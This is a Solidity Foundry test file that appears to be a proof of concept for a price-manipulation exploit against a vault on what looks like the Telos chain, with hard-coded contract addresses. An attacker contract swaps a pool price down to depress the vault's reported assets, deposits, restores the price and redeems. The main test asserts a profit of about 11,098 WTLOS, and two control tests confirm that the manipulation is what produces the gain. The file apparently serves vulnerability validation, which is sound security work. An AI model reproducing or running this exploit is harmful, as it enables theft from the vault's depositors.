// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
interface IERC20V { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IWETHXV { function deposit() external payable; function withdraw(uint256) external; }
interface IERC4626V { function deposit(uint256,address) external returns(uint256); function redeem(uint256,address,address) external returns(uint256); }
interface IVaultV { function asset() external view returns(address); function totalAssets() external view returns(uint256); function totalSupply() external view returns(uint256); function deposit(uint256,address) external returns(uint256); function redeem(uint256,address,address) external returns(uint256); function balanceOf(address) external view returns(uint256); }
interface IPoolV { function globalState() external view returns(uint160,int24,uint16,uint16,uint16,bool); function swap(address,bool,int256,uint160,bytes calldata) external returns(int256,int256); }
interface IEscrowV { function lockDuration() external view returns(uint256); function balanceOf(address) external view returns(uint256); function withdraw() external; }
contract RiveraExecutorV {
    IERC20V constant WTLOS=IERC20V(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IERC20V constant STLOS=IERC20V(0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905);
    IVaultV constant VAULT=IVaultV(0x67e07BFfce318ADbA7b08618CBf4B8E271499197);
    IPoolV constant POOL=IPoolV(0xF9a8400FA03316aF5f49654D43676f8A29B164DC);
    IEscrowV constant ESCROW=IEscrowV(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    receive() external payable {}
    function wrapNative() external payable { IWETHXV(address(WTLOS)).deposit{value:msg.value}(); }
    function wrapAllNative() external { IWETHXV(address(WTLOS)).deposit{value:address(this).balance}(); }
    function mintStlos(uint256 a) external { WTLOS.approve(address(STLOS),a); IERC4626V(address(STLOS)).deposit(a,address(this)); }
    function pushDown(uint160 limit) external { POOL.swap(address(this),true,int256(uint256(type(uint128).max)),limit,hex"01"); }
    function restoreUp(uint160 limit) external { POOL.swap(address(this),false,int256(uint256(type(uint128).max)),limit,hex"01"); }
    function depositVault(uint256 a) external { WTLOS.approve(address(VAULT),a); VAULT.deposit(a,address(this)); }
    function redeemAll() external { VAULT.redeem(VAULT.balanceOf(address(this)),address(this),address(this)); }
    function redeemStlos() external { uint256 s=STLOS.balanceOf(address(this)); if(s>0) IERC4626V(address(STLOS)).redeem(s,address(this),address(this)); }
    function withdrawEscrow() external { ESCROW.withdraw(); }
    function sweepWtlos(address to) external { WTLOS.transfer(to,WTLOS.balanceOf(address(this))); }
    function algebraSwapCallback(int256 a0,int256 a1,bytes calldata) external {
        require(msg.sender==address(POOL),"not pool");
        if(a0>0) STLOS.transfer(msg.sender,uint256(a0));
        if(a1>0) WTLOS.transfer(msg.sender,uint256(a1));
    }
}
contract FreshValidationTest is Test {
    IERC20V constant WTLOS=IERC20V(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IVaultV constant VAULT=IVaultV(0x67e07BFfce318ADbA7b08618CBf4B8E271499197);
    IEscrowV constant ESCROW=IEscrowV(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    uint160 constant RESTORE_2225=uint160(88550787793668023840983285416);
    uint160 constant PUSH_60000=uint160(3945129629379410362911094631);
    function test_chosen_config() public {
        uint256 cap=60000e18;
        RiveraExecutorV atk=new RiveraExecutorV();
        vm.deal(address(this),cap); atk.wrapNative{value:cap}(); atk.mintStlos(45000e18);
        atk.pushDown(PUSH_60000);
        uint256 ta=VAULT.totalAssets();
        atk.depositVault(10000e18);
        atk.restoreUp(RESTORE_2225);
        uint256 g0=gasleft();
        atk.redeemAll();
        uint256 liq=WTLOS.balanceOf(address(atk));
        atk.redeemStlos();
        uint256 esc=ESCROW.balanceOf(address(atk));
        uint256 gasUsed=g0-gasleft();
        console2.log("ta_depressed",ta);
        console2.log("liquid_after_share_redeem",liq);
        console2.log("escrow_locked_tlos",esc);
        console2.log("total_wealth",liq+esc);
        console2.log("gross_profit_wtlos",liq+esc-cap);
        console2.log("lock_duration",ESCROW.lockDuration());
        console2.log("withdraw_redeem_gas",gasUsed);
        assertEq(liq+esc-cap,11098211265183717688136);
        assertEq(ESCROW.lockDuration(),864000);
    }
    function test_negative_no_manipulation() public {
        uint256 cap=60000e18;
        RiveraExecutorV atk=new RiveraExecutorV();
        vm.deal(address(this),cap); atk.wrapNative{value:cap}();
        atk.depositVault(10000e18);
        atk.redeemAll();
        uint256 afterW=WTLOS.balanceOf(address(atk));
        console2.log("no_manip_after",afterW);
        assertLe(afterW,cap,"plain deposit/redeem must not profit");
    }
    function test_negative_push_only_no_deposit() public {
        uint256 cap=60000e18;
        RiveraExecutorV atk=new RiveraExecutorV();
        vm.deal(address(this),cap); atk.wrapNative{value:cap}(); atk.mintStlos(45000e18);
        atk.pushDown(PUSH_60000);
        atk.restoreUp(RESTORE_2225);
        atk.redeemStlos();
        vm.warp(block.timestamp+ESCROW.lockDuration()+1);
        atk.withdrawEscrow(); atk.wrapAllNative();
        uint256 afterW=WTLOS.balanceOf(address(atk));
        console2.log("no_deposit_after",afterW);
        assertLt(afterW,cap,"manipulation without deposit loses swap fees");
    }
}
